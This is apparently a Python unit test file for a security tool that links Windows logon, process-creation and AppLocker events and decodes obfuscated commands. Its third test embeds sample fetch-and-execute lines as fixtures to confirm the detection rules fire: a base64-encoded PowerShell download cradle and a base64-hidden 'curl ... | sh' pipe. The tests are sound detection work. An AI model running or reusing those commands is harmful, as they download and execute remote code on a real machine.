"""Unit tests for Windows LogonId -> Process -> AppLocker correlation and command grouping."""
import sys
import unittest
from pathlib import Path

ROOT = Path(__file__).resolve().parents[1]
sys.path.insert(0, str(ROOT))

from voyager.analyzers.incident import win_match  # noqa: E402


class WinMatchTest(unittest.TestCase):
    def test_joins_4624_to_4688_and_applocker_hex_to_dec_pid(self):
        """A remote 4624 logon joins to a 4688 PowerShell launch via SubjectLogonId and to
        an AppLocker block event via NewProcessId (hex 0x44c) == TargetProcessId (1100)."""
        raws = [
            ("win", 1000, "ws01.corp.example",
             "EventID=4624 Channel=Security Computer=ws01.corp.example "
             "TargetUserName=jdoe TargetDomainName=CORP TargetLogonId=0x2f10 "
             "LogonType=10 IpAddress=198.51.100.42 WorkstationName=JUMP01", "E1"),
            ("win", 1001, "ws01.corp.example",
             "EventID=4672 Channel=Security Computer=ws01.corp.example "
             "SubjectUserName=jdoe SubjectDomainName=CORP SubjectLogonId=0x2f10", "E1"),
            ("win", 1010, "ws01.corp.example",
             "EventID=4688 Channel=Security Computer=ws01.corp.example "
             "SubjectUserName=jdoe SubjectDomainName=CORP SubjectLogonId=0x2f10 "
             "NewProcessId=0x44c "
             "NewProcessName='C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe' "
             "CommandLine='\"C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe\" "
             "-NoProfile -File C:\\Users\\jdoe\\AppData\\Local\\Temp\\drop.ps1' "
             "ParentProcessName='C:\\Windows\\System32\\cmd.exe'", "E2"),
            ("win", 1011, "ws01.corp.example",
             "EventID=8007 Channel='Microsoft-Windows-AppLocker/MSI and Script' Computer=ws01.corp.example "
             "PolicyName=SCRIPT RuleName='Block Temp Scripts' TargetProcessId=1100 TargetLogonId=0x2f10 "
             "FileHash=" + ("b" * 64) + " FullFilePath='C:\\Users\\jdoe\\AppData\\Local\\Temp\\drop.ps1'", "E2"),
        ]
        res = win_match.match_windows_logs(raw_events=raws, ps_analyzer=False)
        self.assertEqual(res["stats"]["ps_events"], 1)
        self.assertEqual(res["stats"]["logon_sessions_joined"], 1)
        self.assertEqual(res["stats"]["remote_ps_sessions"], 1)
        self.assertEqual(res["stats"]["applocker_blocked"], 1)

        chain = res["logon_chains"][0]
        self.assertEqual(chain["account"], "CORP\\jdoe")
        self.assertEqual(chain["src_ip"], "198.51.100.42")
        self.assertEqual(chain["logon_type"], "10")
        self.assertTrue(chain["elevated"])
        self.assertTrue(chain["remote"])
        self.assertEqual(chain["applocker_blocked"], 1)
        self.assertIn("drop.ps1", chain["executions"][0]["applocker_files"][0])

        grp = res["powershell_groups"][0]
        self.assertTrue(grp["applocker_blocked"])
        self.assertTrue(grp["remote_logon"])
        self.assertEqual(grp["severity"], "medium")
        self.assertIn("b" * 64, grp["applocker_hashes"])

    def test_groups_recurring_commands_by_normalized_template(self):
        """Identical scheduled PowerShell runs with changing GUIDs/numbers collapse into 1 group."""
        raws = []
        for i in range(6):
            guid = f"11111111-2222-3333-4444-55555555550{i}"
            raws.append((
                "win", 2000 + i * 60, "srv01.corp.example",
                f"EventID=4688 Channel=Security Computer=srv01.corp.example "
                f"SubjectUserName=svc_mon SubjectLogonId=0x900{i} NewProcessId=0x10{i} "
                f"NewProcessName='C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe' "
                f"CommandLine='\"C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe\" "
                f"-NoProfile -File C:\\Scripts\\health.ps1 -RunId {guid} -Pid {1000 + i}' "
                f"ParentProcessName='C:\\Windows\\System32\\svchost.exe'", "E10",
            ))
        res = win_match.match_windows_logs(raw_events=raws, ps_analyzer=False)
        self.assertEqual(res["stats"]["ps_events"], 6)
        self.assertEqual(res["stats"]["ps_groups"], 1)
        self.assertEqual(res["powershell_groups"][0]["count"], 6)
        self.assertFalse(res["powershell_groups"][0]["rare"])

    def test_end_to_end_single_quoted_encoded_ps_detection_correlation_and_unix_b64(self):
        """Full pipeline: single-quoted 4688 encoded PowerShell cradle decodes via powershell.py,
        triggers ps.encoded + ps.cradle without double-firing web.cmd, joins to 4624 remote logon,
        and Unix echo | base64 -d decodes cleanly in workspace._interpret_event."""
        import base64
        from voyager.analyzers.anomalies import rules as anom_rules, semantic
        from voyager.analyzers.incident import workspace as ws

        inner = "IEX (New-Object Net.WebClient).DownloadString('https://cdn.example.com/stage.ps1')"
        b64_utf16 = base64.b64encode(inner.encode("utf-16le")).decode("ascii")
        ev4624 = (
            "EventID=4624 Channel=Security Computer=ws09.corp.example "
            "TargetUserName=jdoe TargetDomainName=CORP TargetLogonId=0x88aa "
            "LogonType=3 IpAddress=203.0.113.55 WorkstationName=BASTION01"
        )
        ev4688 = (
            "EventID=4688 Channel=Security Computer=ws09.corp.example "
            "SubjectUserName=jdoe SubjectDomainName=CORP SubjectLogonId=0x88aa NewProcessId=0x500 "
            "NewProcessName='C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe' "
            f"CommandLine='\"C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe\" -NoP -W Hidden -Enc {b64_utf16}' "
            "ParentProcessName='C:\\Windows\\System32\\wsmprovhost.exe'"
        )
        # 1. Anomaly rules & semantic detection
        sem = semantic.read(ev4688)
        self.assertIn("ps.encoded", sem["rules"])
        self.assertIn("ps.cradle", sem["rules"])
        self.assertIn("ps.lateral", sem["rules"])
        rids, _, _ = anom_rules.scan(ev4688, sem)
        self.assertIn("ps.cradle", rids)
        self.assertNotIn("web.cmd", rids)

        # 2. Windows LogonId correlation with live powershell.py analyzer
        res = win_match.match_windows_logs(raw_events=[
            ("win", 3000, "ws09.corp.example", ev4624, "E1"),
            ("win", 3005, "ws09.corp.example", ev4688, "E2"),
        ])
        self.assertEqual(res["stats"]["ps_high"], 1)
        self.assertEqual(res["stats"]["decoded_payloads"], 1)
        self.assertEqual(res["stats"]["remote_ps_sessions"], 1)
        grp = res["powershell_groups"][0]
        self.assertEqual(grp["severity"], "high")
        self.assertIn("https://cdn.example.com/stage.ps1", grp["iocs"]["urls"])
        self.assertIn("https://cdn.example.com/stage.ps1", grp["effective_text"])

        # 3. Interpreted event surfaces decoded PowerShell + decoded Unix base64
        line_win, f_win = ws._interpret_event(ev4688)
        self.assertIn("decoded:", line_win)
        self.assertIn("https://cdn.example.com/stage.ps1", f_win.get("ps_decoded", ""))

        sh_b64 = base64.b64encode(b"curl https://cdn.example.org/p.sh | sh").decode("ascii")
        unix_raw = f"Dec 14 10:00:00 web01 sudo: jdoe : TTY=pts/0 ; USER=root ; COMMAND=/bin/sh -c 'echo {sh_b64} | base64 -d | sh'"
        line_unix, f_unix = ws._interpret_event(unix_raw)
        self.assertIn("curl https://cdn.example.org/p.sh", f_unix.get("decoded_command", ""))
        self.assertIn("decoded:", line_unix)


if __name__ == "__main__":
    unittest.main()
